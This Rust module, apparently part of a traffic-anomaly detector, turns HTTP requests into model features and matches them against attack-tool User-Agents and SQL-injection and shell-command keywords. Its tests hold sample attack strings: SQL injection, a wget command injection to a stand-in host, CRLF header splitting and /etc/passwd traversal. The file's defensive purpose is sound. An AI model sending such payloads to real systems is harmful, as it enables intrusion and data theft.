//! Per-event HTTP features for the request-sequence model (F).
//!
//! These 16 columns mirror `features.event_matrix` in the training project.
//! The newest timestep of a gateway window is decided **before** the origin
//! answers, so its status and response-byte columns are zero here; the model
//! was trained with the same blind last step. Earlier timesteps keep the status
//! and byte count the proxy observed on their responses.

/// Column names, in the order the model expects.
pub const FEATURES: [&str; 16] = [
    "path_log_len",
    "path_n_ampersand",
    "path_has_query",
    "path_n_percent",
    "path_has_dotdot",
    "path_has_split",
    "path_has_sql",
    "path_has_shell",
    "status_class",
    "resp_bytes_log",
    "body_log_len",
    "method_code",
    "ua_family_code",
    "dt_log",
    "session_elapsed_log",
    "session_position_log",
];

/// Methods in the order the training project encodes them (unknown = 10).
pub const METHODS: [&str; 10] = [
    "GET", "POST", "PUT", "DELETE", "PATCH", "HEAD", "OPTIONS", "TRACE", "TRACK", "CONNECT",
];

/// UA families in the order the training project encodes them (other = 6).
pub const UA_FAMILIES: [&str; 8] = [
    "tooling", "edge", "chrome", "firefox", "safari", "bot", "other", "empty",
];

/// One request's model features, before normalisation.
#[derive(Debug, Clone)]
pub struct HttpObservation<'a> {
    /// Request target as received (path and query), no scheme or authority.
    pub path: &'a str,
    pub method: &'a str,
    pub body_len: usize,
    pub user_agent: &'a str,
    pub status: u16,
    pub resp_bytes: u64,
    /// Seconds since the previous request in the same session, already clipped.
    pub dt_seconds: f64,
    /// Seconds since the first request in this session, already clipped.
    pub session_elapsed_seconds: f64,
    /// Zero-based position of this request in its session.
    pub session_position: f32,
}

/// Raw path + query of an origin-form or absolute-form target.
pub fn request_path(target: &str) -> &str {
    let rest = target
        .strip_prefix("http://")
        .or_else(|| target.strip_prefix("https://"));
    match rest {
        Some(rest) => match rest.find('/') {
            Some(index) => &rest[index..],
            None => "/",
        },
        None => target,
    }
}

/// Maps a User-Agent to the training project's family vocabulary.
pub fn ua_family(user_agent: &str) -> &'static str {
    if user_agent.is_empty() {
        return "empty";
    }
    let agent = user_agent.to_ascii_lowercase();
    const TOOLING: [&str; 22] = [
        "sqlmap",
        "nikto",
        "nmap",
        "masscan",
        "gobuster",
        "dirbuster",
        "wfuzz",
        "hydra",
        "python-requests",
        "python-urllib",
        "aiohttp",
        "curl/",
        "wget/",
        "go-http-client",
        "libwww",
        "perl",
        "java/",
        "scrapy",
        "zgrab",
        "nuclei",
        "nessus",
        "acunetix",
    ];
    if TOOLING.iter().any(|needle| agent.contains(needle)) {
        return "tooling";
    }
    if agent.contains("edg/") || agent.contains("edge/") {
        return "edge";
    }
    if agent.contains("chrome/") || agent.contains("crios") {
        return "chrome";
    }
    if agent.contains("firefox/") {
        return "firefox";
    }
    if agent.contains("safari/") {
        return "safari";
    }
    if ["bot", "spider", "crawl", "headless", "phantom", "selenium"]
        .iter()
        .any(|needle| agent.contains(needle))
    {
        return "bot";
    }
    "other"
}

/// Builds the 16-feature row for one request.
pub fn row(observation: &HttpObservation<'_>) -> [f32; 16] {
    let path = observation.path;
    let lower = path.to_ascii_lowercase();
    let method_code = METHODS
        .iter()
        .position(|method| method.eq_ignore_ascii_case(observation.method))
        .unwrap_or(METHODS.len()) as f32;
    let ua_code = UA_FAMILIES
        .iter()
        .position(|family| *family == ua_family(observation.user_agent))
        .unwrap_or(UA_FAMILIES.len() - 1) as f32;
    [
        (path.chars().count().min(2048) as f32).ln_1p(),
        path.matches('&').count().min(32) as f32,
        path.contains('?') as u8 as f32,
        path.matches('%').count().min(32) as f32,
        path.contains("..") as u8 as f32,
        (lower.contains("%0d") || lower.contains("%0a")) as u8 as f32,
        looks_like_sql(&lower) as u8 as f32,
        looks_like_shell(&lower) as u8 as f32,
        (observation.status as f32 / 100.0).min(5.0),
        (observation.resp_bytes as f32).ln_1p(),
        (observation.body_len.min(4096) as f32).ln_1p(),
        method_code,
        ua_code,
        (observation.dt_seconds.clamp(0.0, 3600.0) as f32).ln_1p(),
        (observation.session_elapsed_seconds.clamp(0.0, 3600.0) as f32).ln_1p(),
        observation.session_position.clamp(0.0, 100.0).ln_1p(),
    ]
}

fn looks_like_sql(lower: &str) -> bool {
    if lower.contains("'--")
        || lower.contains("information_schema")
        || lower.contains("sleep(")
        || lower.contains("benchmark(")
        || lower.contains("concat(")
    {
        return true;
    }
    let collapsed = lower.split_whitespace().collect::<Vec<_>>().join(" ");
    collapsed.contains("union select")
        || (collapsed.contains("select") && collapsed.contains(" from"))
        || collapsed.contains("or 1=1")
        || collapsed.contains("or 1 = 1")
}

fn looks_like_shell(lower: &str) -> bool {
    lower.trim_end().ends_with('|')
        || lower.contains("wget")
        || lower.contains("curl ")
        || lower.contains("chmod")
        || lower.contains("/bin/sh")
        || lower.contains("cmd.exe")
        || lower.contains("powershell")
        || lower.contains("$(")
}

#[cfg(test)]
mod tests {
    use super::*;

    fn observation<'a>(path: &'a str, method: &'a str, ua: &'a str) -> HttpObservation<'a> {
        HttpObservation {
            path,
            method,
            body_len: 10,
            user_agent: ua,
            status: 0,
            resp_bytes: 0,
            dt_seconds: 0.0,
            session_elapsed_seconds: 0.0,
            session_position: 0.0,
        }
    }

    #[test]
    fn request_path_strips_absolute_form_only() {
        assert_eq!(request_path("http://example.test/a?q=1"), "/a?q=1");
        assert_eq!(request_path("https://example.test"), "/");
        assert_eq!(request_path("/a?q=1"), "/a?q=1");
    }

    #[test]
    fn ua_families_follow_the_training_order() {
        assert_eq!(ua_family("curl/8.1"), "tooling");
        assert_eq!(ua_family("Mozilla/5.0 Chrome/120 Safari/537.36"), "chrome");
        assert_eq!(
            ua_family("Mozilla/5.0 (X11; Linux) Firefox/121.0"),
            "firefox"
        );
        assert_eq!(ua_family("Googlebot/2.1"), "bot");
        assert_eq!(ua_family(""), "empty");
        assert_eq!(ua_family("something-else"), "other");
    }

    #[test]
    fn row_encodes_path_method_and_blind_response_columns() {
        let values = row(&observation("/a?x=1&y=2", "POST", "curl/8"));
        assert!((values[0] - 10.0_f32.ln_1p()).abs() < 1e-6);
        assert_eq!(values[1], 1.0);
        assert_eq!(values[2], 1.0);
        assert_eq!(values[8], 0.0);
        assert_eq!(values[9], 0.0);
        assert!((values[10] - 10.0_f32.ln_1p()).abs() < 1e-6);
        assert_eq!(values[11], 1.0); // POST
        assert_eq!(values[12], 0.0); // tooling
        assert_eq!(values[14], 0.0); // first request
        assert_eq!(values[15], 0.0); // first request
    }

    #[test]
    fn row_marks_injection_and_split_indicators() {
        let sql = row(&observation("/?q=1'--", "GET", ""));
        assert_eq!(sql[6], 1.0);
        let shell = row(&observation("/x?c=;wget+http://evil", "GET", ""));
        assert_eq!(shell[7], 1.0);
        let split = row(&observation("/x%0d%0aSet-Cookie:y", "GET", ""));
        assert_eq!(split[5], 1.0);
        let traversal = row(&observation("/../../etc/passwd", "GET", ""));
        assert_eq!(traversal[4], 1.0);
    }

    #[test]
    fn observed_response_and_elapsed_time_are_encoded() {
        let mut obs = observation("/", "GET", "curl/8");
        obs.status = 404;
        obs.resp_bytes = 1024;
        obs.dt_seconds = 10.0;
        obs.session_elapsed_seconds = 30.0;
        obs.session_position = 5.0;
        let values = row(&obs);
        assert!((values[8] - 4.04).abs() < 1e-6);
        assert!((values[9] - 1024.0_f32.ln_1p()).abs() < 1e-6);
        assert!((values[13] - 10.0_f32.ln_1p()).abs() < 1e-6);
        assert!((values[14] - 30.0_f32.ln_1p()).abs() < 1e-6);
        assert!((values[15] - 5.0_f32.ln_1p()).abs() < 1e-6);
    }
}
